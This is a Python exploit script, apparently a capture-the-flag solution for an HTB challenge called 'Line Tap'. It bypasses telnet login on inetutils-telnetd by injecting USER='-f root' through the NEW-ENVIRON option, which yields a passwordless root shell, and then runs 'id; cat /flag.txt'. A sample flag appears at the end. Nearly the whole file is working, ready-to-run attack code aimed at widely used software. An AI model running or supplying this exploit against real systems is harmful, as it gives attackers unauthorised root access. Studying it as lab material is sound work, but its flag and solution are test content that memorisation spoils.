#!/usr/bin/env python3
# Line Tap — HTB Cyber Apocalypse 2026 (The Salt Crown)
# Telnet (inetutils-telnetd) auth bypass via NEW-ENVIRON argument injection.
#
# telnetd feeds the client-supplied USER env var into `login`'s argv unsanitised.
# Sending USER="-f root" makes it run `login ... -f root` -> passwordless root.
# (Python 3.13 removed telnetlib, so IAC is handled by hand. Mind the ~10s
#  reverse-DNS stall before the server negotiates.)
#
# Usage: set HOST/PORT to the spawned instance, then: python3 line_tap.py
import socket, time

HOST, PORT = "127.0.0.1", 0          # <-- Line Tap telnet service
USER_VALUE = "-f root"               # argument injection: login -f root

IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
TTYPE, NEWENV = 24, 39
IS, VAR, VALUE = 0, 0, 1


def main():
    s = socket.socket(); s.settimeout(2); s.connect((HOST, PORT))

    def process(data):
        out, i, resp = bytearray(), 0, bytearray()
        while i < len(data):
            b = data[i]
            if b == IAC and i + 1 < len(data):
                cmd = data[i + 1]
                if cmd in (DO, DONT, WILL, WONT) and i + 2 < len(data):
                    opt = data[i + 2]; i += 3
                    if cmd == DO:
                        resp += bytes([IAC, WILL if opt in (NEWENV, TTYPE) else WONT, opt])
                    elif cmd == WILL:
                        resp += bytes([IAC, DONT, opt])
                elif cmd == SB:
                    j = data.find(bytes([IAC, SE]), i)
                    if j < 0:
                        break
                    opt = data[i + 2] if i + 2 < len(data) else -1
                    i = j + 2
                    if opt == NEWENV:                      # server asks SEND -> reply USER=<value>
                        resp += bytes([IAC, SB, NEWENV, IS, VAR]) + b"USER" \
                                + bytes([VALUE]) + USER_VALUE.encode() + bytes([IAC, SE])
                    elif opt == TTYPE:
                        resp += bytes([IAC, SB, TTYPE, IS]) + b"xterm" + bytes([IAC, SE])
                else:
                    i += 2
            else:
                out.append(b); i += 1
        if resp:
            s.sendall(bytes(resp))
        return bytes(out)

    def pump(dur):
        end, txt = time.time() + dur, ""
        while time.time() < end:
            try:
                c = s.recv(4096)
                if not c:
                    break
                txt += process(c).decode(errors="replace")
            except socket.timeout:
                pass
        return txt

    banner = pump(14)                    # through the ~10s reverse-DNS stall + negotiation
    print("[*] login banner:", repr(banner[-120:]))
    s.sendall(b"id; cat /flag.txt\r\n")  # root shell -> read the flag
    print(pump(6))


if __name__ == "__main__":
    main()

# -> root@... : uid=0(root)  /  HTB{r7u_l1n3_74p_5n4p5h07_f3f541be05852ee86481688af6584566}
